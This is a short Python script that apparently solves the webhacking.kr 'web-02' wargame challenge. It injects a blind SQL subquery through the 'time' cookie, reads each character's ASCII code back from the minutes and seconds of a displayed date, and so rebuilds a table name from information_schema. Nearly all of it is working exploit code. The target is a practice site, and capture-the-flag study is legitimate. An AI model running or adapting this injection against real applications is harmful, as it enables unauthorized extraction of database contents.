import requests

url = 'https://webhacking.kr/challenge/web-02/'

cookie = {
	"PHPSESSID": "YOUR_PHPSESSID",
	"time": "",
}

payload = "(select ascii(substring(table_name,{},1)) from information_schema.tables where table_schema=database() limit 0,1)"
table_name = ""

for i in range(1, 13):
    cookie["time"] = payload.format(i)
    r = requests.get(url, cookies=cookie)
    res = r.text
    time = res.split('\n')[1] # time = "2070-01-01 09:01:37"
    ascii_code = int(time[14:16]) * 60 + int(time[17:19]) # "01", "37"
    table_name += chr(ascii_code)
    print(table_name)

print(f"Table name found: {table_name}")